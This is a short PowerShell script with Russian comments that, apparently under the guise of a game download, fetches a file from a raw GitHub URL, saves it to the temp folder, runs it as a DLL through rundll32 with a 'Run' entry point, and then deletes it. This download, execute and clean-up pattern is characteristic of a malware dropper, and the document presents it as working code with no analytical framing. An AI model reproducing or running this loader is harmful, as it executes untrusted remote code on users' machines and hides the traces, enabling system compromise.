$ErrorActionPreference = "Stop"

$GameUrl = "https://raw.githubusercontent.com/workiszxc/testz/refs/heads/main/e1090ed9-44f0-4a4a-b228-e41aa7662bd4.tmp"
# Важно: сохраняем файл с расширением .dll, чтобы rundll32 корректно его воспринял
$TempFile = Join-Path ([IO.Path]::GetTempPath()) "e1090ed9-44f0-4a4a-b228-e41aa7662bd4.tmp"

Invoke-WebRequest -Uri $GameUrl -OutFile $TempFile -UseBasicParsing

# Формируем аргументы: "путь_к_файлу",Run
# Кавычки вокруг пути обязательны, если в пути есть пробелы
$Arguments = "`"$TempFile`",Run"

# Запускаем rundll32 и ждём завершения
$proc = Start-Process -FilePath "rundll32.exe" -ArgumentList $Arguments -PassThru
$proc.WaitForExit()

Remove-Item $TempFile -Force -ErrorAction SilentlyContinue
